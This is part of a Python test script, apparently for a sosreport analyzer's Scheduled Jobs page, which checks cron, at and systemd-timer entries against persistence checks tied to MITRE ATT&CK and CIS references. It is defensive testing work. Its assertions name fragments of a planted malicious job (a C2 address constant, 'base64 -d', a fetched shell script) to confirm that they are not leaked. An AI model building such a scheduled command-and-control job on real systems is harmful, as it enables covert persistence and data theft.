          and [f["key"] for f in pg["filters"]] == ["kind", "result", "check"] and [o["value"] for o in pg["filters"][2]["options"]] == [f"J{n}" for n in range(1, 11)]
          and pg["filters"][2]["options"][0]["title"].startswith("J1 · Jacarium check: Suspicious scheduled job (MITRE ATT&CK T1053.003"), pg["filters"])
    bad, at7, quietrow, logonly = rows["cache-refresh.timer"], rows["at job 7"], rows["logrotate.timer"], rows["var/log/cron#1"]
    check("12. a row's verdict: a job a check found is a Violation in the worst check's colour with the checks named; an at job is J4's (Low) and says why what it runs was not judged (sos copies no spool file); a job nothing was found in is Pass",
          bad["_state"]["kind"] == "bad" and bad["_state"]["text"] == "Violation" and bad["_row"]["checks"] == "J1, J8" and bad["_facets"] == {"kind": ["Systemd timer"], "result": ["Violation"], "check": ["J1", "J8"]}
          and at7["_state"]["kind"] == "info" and at7["_row"]["checks"] == "J4" and "sos copies no file of /var/spool/at" in dict(at7["_detail"]["summary"])["Why not judged"]
          and quietrow["_state"] == {"kind": "ok", "text": "Pass", "why": "None of the checks J1-J10 found anything in this job"} and logonly["_state"]["text"] == "Violation" and "no cron table of this sosreport holds it" in dict(logonly["_detail"]["summary"])["Note"],
          (bad["_state"], at7["_state"], quietrow["_state"]))
    d12 = bad["_detail"]
    check("12. a job's detail: the summary, a table of the checks that matched with their references, buttons to Security Checks and to System > Services",
          dict(d12["summary"])["Activates"] == "cache-refresh.service" and dict(d12["summary"])["Program"] == "/bin/sh" and d12["tables"][0]["title"] == "Checks" and [r[0] for r in d12["tables"][0]["rows"]] == ["J1", "J8"]
          and d12["tables"][0]["rows"][0][4] == "T1053.003, T1053.006, T1053.002" and [a["label"] for a in d12["actions"]] == ["Open security checks", "Open services"] and d12["actions"][1]["query"] == "cache-refresh.service", d12["tables"])
    blob12 = json.dumps([JP, sec_jobs.findings(planted), sec_jobs.evaluate(planted)])
    check("12. no command line leaves the parser: not the planted secret, not an argument, not a URL - in no row, detail, JSON, check or finding",
          SECRET not in blob12 and "--env prod" not in blob12 and "/r.sh" not in blob12 and "/c.sh" not in blob12 and "--share" not in blob12 and "base64 -d" not in blob12 and C2_ADDR not in blob12, [x for x in ("--env prod", "r.sh", "--share", "base64 -d") if x in blob12])
    check("12. a job's program is named without what could hold a secret: no environment assignment, no wrapper, no guard, no argument",
          sec_jobs.job_program("API_TOKEN=abc123 nice -n 10 /usr/bin/example-push --key zzz") == "/usr/bin/example-push" and sec_jobs.job_program("[ -x /usr/sbin/example ] && /usr/sbin/example --pw s3") == "/usr/sbin/example"
          and sec_jobs.job_program("cd /srv/app && ./run.sh secret") == "./run.sh" and sec_jobs.job_program("/usr/bin/python3 /opt/app/job.py --token t") == "/usr/bin/python3 /opt/app/job.py"
          and sec_jobs.job_program("/usr/bin/flock;/bin/true") == "/usr/bin/flock" and sec_jobs.job_program("PASSWORD=x") == "" and sec_jobs.job_program("test -f /etc/x") == "a shell test")
    fj = sec_jobs.findings(planted)
    f1 = next(f for f in fj if f["title"].startswith("J1 "))
    check("12. the page's Findings: a line per violated check linked to the page searched for it, how many jobs are listed by kind, what a sosreport never holds of scheduling, what it cannot show at all",
          f1["severity"] == "bad" and f1["link"] == {"tab": "security", "sub_tab": "sec_jobs", "query": "J1"} and any(f["title"] == "29 scheduled jobs listed" and f["detail"] == "14 cron, 3 anacron, 2 at, 10 systemd timer" for f in fj)
          and fj[-2]["title"].startswith("A sosreport does not hold these places a job can be scheduled") and "~/.config/systemd/user" in fj[-2]["title"] and "/var/spool/anacron" in fj[-2]["title"] and fj[-1]["title"] == sc.LIMITS[0], [f["title"][:60] for f in fj])
    h = pages["sec_jobs"]
    check("12. Scheduled Jobs renders on the shared page through /load_tab: the list, the three selects, the Findings strip",
          'id="kindListPanel"' in h and '"label": "Schedule"' in h and all(f'data-kind-facet="{k}"' in h for k in ("kind", "result", "check")) and "J1 Suspicious scheduled job: 8 found" in h and "29 scheduled jobs listed" in h
          and "A sosreport does not hold these places a job can be scheduled" in h and "A sosreport cannot show: memory contents" in h)
    j1 = allp[""]["J1"]
    check("12. on Security Checks a J check is a row like the others (shown on Scheduled Jobs); what it found links to the job's own detail; the button opens the page searched for the check - and unsearched for a check that found nothing",
          j1["_row"]["area"] == "Scheduled Jobs" and j1["_detail"]["tables"][0]["rows"][0][1] == {"link": {"text": "etc/cron.d/sysupdate:1", "tab": "security", "sub_tab": "sec_jobs", "query": "detail=etc/cron.d/sysupdate:1", "title": "Security > Scheduled Jobs, this job"}}
          and j1["_detail"]["actions"][0] == {"label": "Open Scheduled Jobs", "tab": "security", "sub_tab": "sec_jobs", "query": "J1", "title": "Security > Scheduled Jobs, searched for J1"}
          and sec_checks.parse(quiet)[""]["J1"]["_detail"]["actions"][0] == {"label": "Open Scheduled Jobs", "tab": "security", "sub_tab": "sec_jobs", "query": "", "title": "Security > Scheduled Jobs"}, j1["_detail"]["actions"])
    QJ = sec_jobs.parse(quiet)[""]
    check("12. quiet: the same sources without the planted ones; every job is Pass; cron.allow exists (J5 passes and says how many accounts it lists)",
          len(QJ) == 15 and all(o["_state"]["text"] == "Pass" for o in QJ.values()) and Q["J5"]["note"] == "/etc/cron.allow lists 2 accounts" and Q["J4"]["note"].startswith("at is not installed"), {k: o["_state"]["text"] for k, o in QJ.items() if o["_state"]["text"] != "Pass"})
    check("12. the references as verified: CIS 2.4.1.8 (crontab) and 2.4.2.1 (at) of the benchmark's v2.0.0; ATT&CK's Cron, Systemd Timers and At by their current ids - not the revoked T1053.001 (At (Linux)); the hashes of system files for rpm -Va",
          C["J5"]["refs"] == ["CIS RHEL 9 Benchmark v2.0.0 2.4.1.8 (Ensure crontab is restricted to authorized users)"] and C["J6"]["refs"] == ["CIS RHEL 9 Benchmark v2.0.0 2.4.2.1 (Ensure at is restricted to authorized users)"]
          and C["J1"]["refs"] == ["MITRE ATT&CK T1053.003 (Scheduled Task/Job: Cron)", "MITRE ATT&CK T1053.006 (Scheduled Task/Job: Systemd Timers)", "MITRE ATT&CK T1053.002 (Scheduled Task/Job: At)"]
          and C["J4"]["refs"] == ["MITRE ATT&CK T1053.002 (Scheduled Task/Job: At)"] and not any("T1053.001" in r for r in allrefs) and any("RHEL-09-214030" in r for r in C["J9"]["refs"]) and sc.reference_short("J5") == "CIS 2.4.1.8")

    print("scheduled jobs: what is not in the report")
    ej = sec_jobs.parse(empty)
    check("12. a report that holds nothing: no row, and the strip says once that none of the 10 checks was judged, with the files looked for - then what a sosreport never holds",
          "" not in ej and [f["title"] for f in sec_jobs.findings(empty)][0] == "Nothing the 10 security checks read is in this sosreport: none judged" and not any(f["severity"] == "good" for f in sec_jobs.findings(empty))
          and all(x in sec_jobs.findings(empty)[0]["detail"] for x in ("etc/crontab", "var/spool/cron", "etc/anacrontab", "sos_commands/atd/atq", "etc/cron.allow", "etc/at.allow", sec_jobs.LIST_TIMERS, "sos_commands/rpm/rpm_-Va", "sos_commands/systemd/ls_-alZR_.lib.systemd")),
          [f["title"] for f in sec_jobs.findings(empty)])
    lone = fresh("cronalone", {"etc/crontab": "SHELL=/bin/bash\n# m h dom mon dow user command\n5 1 * * * root /usr/sbin/example-nightly --all\n"})
    LJ, lf = by_id(sec_jobs.evaluate(lone)), sec_jobs.findings(lone)
    check("12. a report with etc/crontab alone: its job is a row and J1, J3 and J5 are judged on it; the checks whose input is missing are not judged and each names the file - the crontabs, at's queue (and the sos version that collects it), the timers, rpm -Va, the listing",
          list(sec_jobs.parse(lone)[""]) == ["etc/crontab:3", "cron access"] and {cid for cid, r in LJ.items() if r["verdict"] == "pass"} == {"J1", "J3", "J5"} and all(r["verdict"] == "missing" for cid, r in LJ.items() if cid not in ("J1", "J3", "J5"))
          and LJ["J2"]["looked"][0] == "var/spool/cron" and LJ["J4"]["looked"] == ["sos_commands/atd/atq", "sos_commands/atd/ls_-alZR_.var.spool.at"] and "4.12.1" in LJ["J4"]["reason"] and LJ["J6"]["looked"] == ["etc/at.allow", "etc/at.deny"]
          and sec_jobs.LIST_TIMERS in LJ["J7"]["looked"] and LJ["J10"]["looked"][0] == "sos_commands/systemd/ls_-alZR_.lib.systemd", {cid: r["verdict"] for cid, r in LJ.items()})
    title = lambda start: next((f for f in lf if f["title"].startswith(start)), {"detail": ""})   # noqa: E731
    check("12. ... and the inventory's own inputs that are not there are said too, each with the file looked for: anacrontab, the cron log, the list of the timers",
          "etc/anacrontab" in title("No anacron table in this sosreport")["detail"] and "var/log/cron" in title("No cron log in this sosreport")["detail"] and sec_jobs.LIST_TIMERS in title("No list of the timers in this sosreport")["detail"]
          and "var/spool/cron" in title("No user crontab directory in this sosreport: J2 not judged")["detail"] and any(f["title"] == "1 scheduled job listed" for f in lf), [f["title"] for f in lf])
    lt = lambda *cells: "{:<27} {:<8} {:<27} {:<7} {:<21} {}\n".format(*cells)   # noqa: E731
    names_only = fresh("timernames", {sec_jobs.LIST_TIMERS: lt("NEXT", "LEFT", "LAST", "PASSED", "UNIT", "ACTIVATES") + lt("Tue 2026-10-13 00:00:00 UTC", "9h left", "Mon 2026-10-12 00:00:01 UTC", "14h ago", "example-rotate.timer", "example-rotate.service")
                                                             + lt("-", "-", "-", "-", "run-u412.timer", "run-u412.service") + lt("n/a", "n/a", "n/a", "n/a", "example-plain.timer", "example-plain.service") + "\n3 timers listed.\n",
                                      sec_jobs.STATUS: "● example-rotate.timer - Rotate (made-up)\n     Loaded: loaded (/etc/systemd/system/example-rotate.timer; enabled; preset: disabled)\n     Active: active (waiting)\n\n"
                                                       "● run-u412.timer - /usr/bin/example-once\n     Loaded: loaded (/run/systemd/transient/run-u412.timer; transient)\n     Active: active (waiting)\n"})
    NJ, nrows = by_id(sec_jobs.evaluate(names_only)), sec_jobs.parse(names_only)[""]
    check("12. timers known by name only (list-timers and status, no unit file): they are rows with their runs, placed by the Loaded: path (local, transient: J8); one without that line is not placed and reads Not judged, never Pass - what it starts is not in the report - and J7 is not judged",
          nrows["example-rotate.timer"]["_row"]["next"] == "Tue 2026-10-13 00:00:00 UTC" and nrows["example-rotate.timer"]["_row"]["source"] == O["local"] and nrows["run-u412.timer"]["_row"]["source"] == O["transient"] and nrows["run-u412.timer"]["_row"]["next"] == ""
          and nrows["example-rotate.timer"]["_row"]["file"] == "/etc/systemd/system/example-rotate.timer (not in this sosreport)" and "example-rotate.service starts is not in this sosreport" in dict(nrows["example-rotate.timer"]["_detail"]["summary"])["Why not judged"]
          and nrows["example-plain.timer"]["_row"]["source"] == O[""] and nrows["example-plain.timer"]["_state"]["kind"] == "muted" and nrows["example-plain.timer"]["_state"]["text"] == "Not judged" and "1 without a unit file or a Loaded: line" in NJ["J8"]["note"]
          and set(names(NJ["J8"])) == {"example-rotate.timer", "run-u412.timer"} and NJ["J7"]["verdict"] == "missing" and any(f["title"] == "No timer unit file in this sosreport" for f in sec_jobs.findings(names_only)), {k: o["_row"] for k, o in nrows.items()})
    spool = fresh("atlisting", {"sos_commands/atd/ls_-alZR_.var.spool.at": "/var/spool/at:\ntotal 8\ndrwx------. 3 root root system_u:object_r:user_cron_spool_t:s0 4096 Oct 12 03:40 .\n"
                                                                             "-rwx------. 1 backup backup system_u:object_r:user_cron_spool_t:s0 3120 Oct 12 03:40 a0000901c7b176\n", "etc/at.allow": "root\n", "etc/at.deny": ""})
    SJ = by_id(sec_jobs.evaluate(spool))
    check("12. at without atq: the spool's listing names the job, its owner and its time (from the file's name); at.allow exists: J6 passes and says at.deny is ignored",
          names(SJ["J4"]) == ["at job 9"] and "queued for backup, once, 2026-10-13 02:30 UTC" in SJ["J4"]["items"][0]["what"] and SJ["J6"]["verdict"] == "pass" and "at.deny exists too and is ignored" in SJ["J6"]["note"], (SJ["J4"]["items"], SJ["J6"]))
    tabs = {"var/spool/cron/crontabs/www-data": "*/5 * * * * /usr/bin/php /srv/www/example-poll.php\n", "var/spool/cron/crontabs/svc": "0 1 * * * /opt/svc/bin/nightly\n", "var/spool/cron/crontabs/ldapuser": "0 2 * * * /usr/bin/true\n",
            "var/spool/cron/crontabs/root": "0 3 * * * /home/user/tools/cleanup.sh\n"}
    nopw = by_id(sec_jobs.evaluate(fresh("spoolnopasswd", tabs)))
    withpw = by_id(sec_jobs.evaluate(fresh("spoolpasswd", dict(tabs, **{"etc/passwd": "root:x:0:0::/root:/bin/bash\nwww-data:x:33:33::/var/www:/usr/sbin/nologin\nsvc:x:1500:1500::/opt/svc:/sbin/nologin\nalice:x:1001:1001::/home/user:/bin/bash\n"}))))
    check("12. the users' crontabs (Debian's var/spool/cron/crontabs too): without etc/passwd J2 is not judged and names it; with it a system account and an account without a login shell are found, an account that is not local is said and not judged; "
          "root's job from a user's home is J3",
          nopw["J2"]["verdict"] == "missing" and nopw["J2"]["looked"] == ["etc/passwd"] and names(withpw["J2"]) == ["svc", "www-data"] and "cannot log in (shell /sbin/nologin)" in withpw["J2"]["items"][0]["what"] and "ldapuser" in withpw["J2"]["note"]
          and names(withpw["J3"]) == ["var/spool/cron/crontabs/root:1"] and names(nopw["J3"]) == ["var/spool/cron/crontabs/root:1"] and "no etc/passwd" in nopw["J3"]["note"], (nopw["J2"], withpw["J2"]))
    unit = "[Unit]\nDescription=made-up\n\n[Timer]\nOnCalendar=daily\n"
    owned = by_id(sec_jobs.evaluate(fresh("libowner", {"usr/lib/systemd/system/example-a.timer": unit, "usr/lib/systemd/system/example-a.service": "[Service]\nExecStart=/usr/bin/example-a\n", "sos_commands/rpm/rpm_-Va": "",
                                                        "sos_commands/systemd/ls_-lR_.lib.systemd": "/lib/systemd/system:\ntotal 8\n-rw-r--r--. 1 svcuser root 120 Sep 10 09:00 example-a.timer\n-rw-r--r--. 1 root root 80 Sep 10 09:00 example-a.service\n"})))
    check("12. the listing of an older sos (ls -lR) is read too: a timer's unit that root does not own; an empty rpm -Va capture is not a pass; a timer whose service is among the collected units exists",
          names(owned["J10"]) == ["/lib/systemd/system/example-a.timer"] and owned["J10"]["items"][0]["what"] == "owned by svcuser" and owned["J9"]["verdict"] == "missing" and "empty" in owned["J9"]["reason"] and owned["J7"]["verdict"] == "pass", (owned["J10"], owned["J9"]))
    cronline = lambda day, t: f"Oct {day} {t} web CROND[9]: (root) CMD (/usr/sbin/example-nightly --all)\n"   # noqa: E731
    rotated = fresh("cronrotated", {"etc/crontab": "5 1 * * * root /usr/sbin/example-nightly --all\n", "var/log/cron": cronline(12, "01:05:01"), "var/log/cron-20261011": cronline(10, "01:05:01") + cronline(11, "01:05:01"),
                                    "etc/anacrontab": "1\t5\tcron.daily\tnice run-parts /etc/cron.daily\n", "var/spool/anacron/cron.daily": "20261012\n"})
    rr = sec_jobs.parse(rotated)[""]
    check("12. rotated cron logs (sos --all-logs) are counted, the live one last: the last run is the newest; anacron's own timestamp is read where a report holds it (sos does not copy it)",
          rr["etc/crontab:1"]["_row"]["last"] == "Oct 12 01:05:01" and rr["etc/crontab:1"]["status"]["runsLogged"] == 3 and rr["etc/anacrontab:1"]["_row"]["last"] == "20261012", (rr["etc/crontab:1"]["_row"], rr["etc/anacrontab:1"]["_row"]))
finally:
    shutil.rmtree(WORK, ignore_errors=True)

failed = [label for label, ok in results if not ok]
print(f"\n{len(results) - len(failed)}/{len(results)} checks passed")
sys.exit(1 if failed else 0)
